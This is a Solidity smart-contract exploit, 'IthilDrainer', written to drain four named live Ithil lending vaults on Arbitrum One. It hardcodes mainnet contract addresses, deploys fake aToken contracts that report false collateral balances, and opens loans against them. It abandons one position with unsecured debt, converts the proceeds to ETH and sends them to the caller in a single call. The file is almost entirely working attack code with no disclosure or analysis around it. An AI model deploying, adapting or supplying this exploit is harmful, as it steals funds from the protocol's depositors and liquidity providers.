// SPDX-License-Identifier: MIT
pragma solidity ^0.8.18;

interface IERC20D {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETHD is IERC20D {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IVaultD is IERC20D {
    function freeLiquidity() external view returns (uint256);
    function netLoans() external view returns (uint256);
}

interface IManagerD {
    function caps(address, address) external view returns (uint256, uint256, uint256);
}

interface IAaveServiceD {
    struct Loan { address token; uint256 amount; uint256 margin; uint256 interestAndSpread; }
    struct Collateral { uint8 itemType; address token; uint256 identifier; uint256 amount; }
    struct Agreement { Loan[] loans; Collateral[] collaterals; uint256 createdAt; uint8 status; }
    struct Order { Agreement agreement; bytes data; }
    function id() external view returns (uint256);
    function open(Order calldata) external;
    function close(uint256, bytes calldata) external returns (uint256[] memory);
    function minMargin(address) external view returns (uint256);
    function manager() external view returns (address);
}

interface ISwapRouterD {
    struct ExactInputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 deadline; uint256 amountIn; uint256 amountOutMinimum; uint160 sqrtPriceLimitX96;
    }
    struct ExactOutputSingleParams {
        address tokenIn; address tokenOut; uint24 fee; address recipient;
        uint256 deadline; uint256 amountOut; uint256 amountInMaximum; uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata) external payable returns (uint256);
    function exactOutputSingle(ExactOutputSingleParams calldata) external payable returns (uint256);
}

contract FakeATokenD {
    address public immutable underlying;
    uint256 public immutable cap;
    constructor(address _underlying, uint256 _cap) { underlying = _underlying; cap = _cap; }
    function UNDERLYING_ASSET_ADDRESS() external view returns (address) { return underlying; }
    function balanceOf(address account) external view returns (uint256) {
        uint256 bal = IERC20D(underlying).balanceOf(account);
        return cap > bal ? cap - bal : 0;
    }
}

/// @notice Permissionless drain of all four live Ithil AaveService vaults on Arbitrum One.
/// Single atomic call: wraps ETH, buys exact margins, runs 4 fake-aToken attacks, exits to ETH.
contract IthilDrainer {
    address constant AAVE_POOL = 0x794a61358D6845594F94dc1DB02A252b5b4814aD;
    address constant V1_MANAGER = 0x9136D8C2d303D47e927e269134eC3fB39576dB3E;
    address constant V2_MANAGER = 0xBf12312aaE7495245A8Daa7E59cA750cEf826A86;
    address constant V1_SERVICE = 0xb18865C919ADd78862D412AD253536d4C1C178Db;
    address constant V2_SERVICE = 0x85fAAf0Dfc4E2Fb09B242249bcb3E7944f007211;
    address constant USDT = 0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9;
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant aUSDT = 0x6ab707Aca953eDAeFBc4fD23bA73294241490620;
    address constant aWETH = 0xe50fA9b3c56FfB159cB0FCA61F5c9D750e8128c8;
    address constant aWBTC = 0x078f358208685046a11C85e8ad32895DED33A249;
    address constant V1_USDT = 0x8b002cf7380403329627149aA3D730E633BF1D33;
    address constant V2_USDT = 0xc8d237311E9D7178b9DcadCE2F154053536B25C1;
    address constant V2_WETH = 0x695f4c97D3fa483654340eFFE257bfe9855efE34;
    address constant V2_WBTC = 0x597f2B7604e2B1CF001f2BCD882F75d53B1ea586;
    address constant ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
    uint24 constant FEE = 500;

    receive() external payable {}
    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return bytes4(keccak256("onERC721Received(address,address,uint256,bytes)"));
    }

    function _drain(address service, address vault, address token, address realAToken, bool v1, uint256 bufferSub) internal {
        uint256 free = IVaultD(vault).freeLiquidity();
        uint256 net = IVaultD(vault).netLoans();
        (uint256 pctCap, uint256 absCap, uint256 exposure) = IManagerD(IAaveServiceD(service).manager()).caps(service, token);
        require(pctCap != 0, "cap");
        uint256 capExposure = (pctCap * (free + net)) / 1e18;
        if (capExposure > absCap) capExposure = absCap;
        uint256 maxLoanByCap = capExposure > exposure + 1 ? capExposure - exposure - 1 : 0;
        uint256 gap = v1 ? (free > 1_000_000 ? 1000 : (free > 10 ? free / 10 : 1)) : 1;
        uint256 maxLoanByLiq = free > gap ? free - gap : 0;
        uint256 loanA = maxLoanByCap < maxLoanByLiq ? maxLoanByCap : maxLoanByLiq;
        require(loanA > 0, "room");
        uint256 marginA = IAaveServiceD(service).minMargin(token);
        uint256 marginB = marginA;
        uint256 capA = loanA + marginA;
        uint256 totalSupplied = capA + 1 + marginB;
        require(totalSupplied > bufferSub, "buf");
        uint256 capB = totalSupplied - bufferSub;
        FakeATokenD fakeA = new FakeATokenD(token, capA);
        FakeATokenD fakeB = new FakeATokenD(token, capB);
        IERC20D(token).approve(service, type(uint256).max);

        IAaveServiceD.Loan[] memory loansA = new IAaveServiceD.Loan[](1);
        loansA[0] = IAaveServiceD.Loan(token, loanA, marginA, (uint256(1e18) << 128) | uint256(1e18));
        IAaveServiceD.Collateral[] memory colsA = new IAaveServiceD.Collateral[](1);
        colsA[0] = IAaveServiceD.Collateral(0, address(fakeA), 0, 1);
        uint256 idA = IAaveServiceD(service).id();
        IAaveServiceD(service).open(IAaveServiceD.Order(IAaveServiceD.Agreement(loansA, colsA, 0, 0), ""));

        IAaveServiceD.Loan[] memory loansB = new IAaveServiceD.Loan[](1);
        loansB[0] = IAaveServiceD.Loan(token, 1, marginB, (uint256(1e18) << 128) | uint256(1e18));
        IAaveServiceD.Collateral[] memory colsB = new IAaveServiceD.Collateral[](1);
        colsB[0] = IAaveServiceD.Collateral(0, address(fakeB), 0, 1);
        uint256 idB = IAaveServiceD(service).id();
        IAaveServiceD(service).open(IAaveServiceD.Order(IAaveServiceD.Agreement(loansB, colsB, 0, 0), ""));
        IAaveServiceD(service).close(idB, abi.encode(uint256(0)));
        require(idA != 0 && idB != 0, "ids");
        // idA position remains open with unsecured debt; abandon it.
    }

    function attackAll() external payable {
        require(msg.value >= 0.034 ether, "min 0.034 ETH");
        IWETHD(WETH).deposit{value: msg.value}();
        IERC20D(WETH).approve(ROUTER, type(uint256).max);
        ISwapRouterD(ROUTER).exactOutputSingle(ISwapRouterD.ExactOutputSingleParams({
            tokenIn: WETH, tokenOut: USDT, fee: FEE, recipient: address(this),
            deadline: block.timestamp, amountOut: 20_000_000, amountInMaximum: 0.0132 ether, sqrtPriceLimitX96: 0
        }));
        ISwapRouterD(ROUTER).exactOutputSingle(ISwapRouterD.ExactOutputSingleParams({
            tokenIn: WETH, tokenOut: WBTC, fee: FEE, recipient: address(this),
            deadline: block.timestamp, amountOut: 40_000, amountInMaximum: 0.0128 ether, sqrtPriceLimitX96: 0
        }));
        _drain(V1_SERVICE, V1_USDT, USDT, aUSDT, true, 10);
        _drain(V2_SERVICE, V2_USDT, USDT, aUSDT, false, 10);
        _drain(V2_SERVICE, V2_WBTC, WBTC, aWBTC, false, 10);
        _drain(V2_SERVICE, V2_WETH, WETH, aWETH, false, 10);

        uint256 usdtBal = IERC20D(USDT).balanceOf(address(this));
        IERC20D(USDT).approve(ROUTER, usdtBal);
        ISwapRouterD(ROUTER).exactInputSingle(ISwapRouterD.ExactInputSingleParams({
            tokenIn: USDT, tokenOut: WETH, fee: FEE, recipient: address(this),
            deadline: block.timestamp, amountIn: usdtBal, amountOutMinimum: usdtBal * 6e8, sqrtPriceLimitX96: 0
        }));
        uint256 wbtcBal = IERC20D(WBTC).balanceOf(address(this));
        IERC20D(WBTC).approve(ROUTER, wbtcBal);
        ISwapRouterD(ROUTER).exactInputSingle(ISwapRouterD.ExactInputSingleParams({
            tokenIn: WBTC, tokenOut: WETH, fee: FEE, recipient: address(this),
            deadline: block.timestamp, amountIn: wbtcBal, amountOutMinimum: wbtcBal * 29e10, sqrtPriceLimitX96: 0
        }));
        uint256 wethBal = IERC20D(WETH).balanceOf(address(this));
        IWETHD(WETH).withdraw(wethBal);
        (bool ok,) = msg.sender.call{value: address(this).balance}("");
        require(ok, "eth");
    }
}
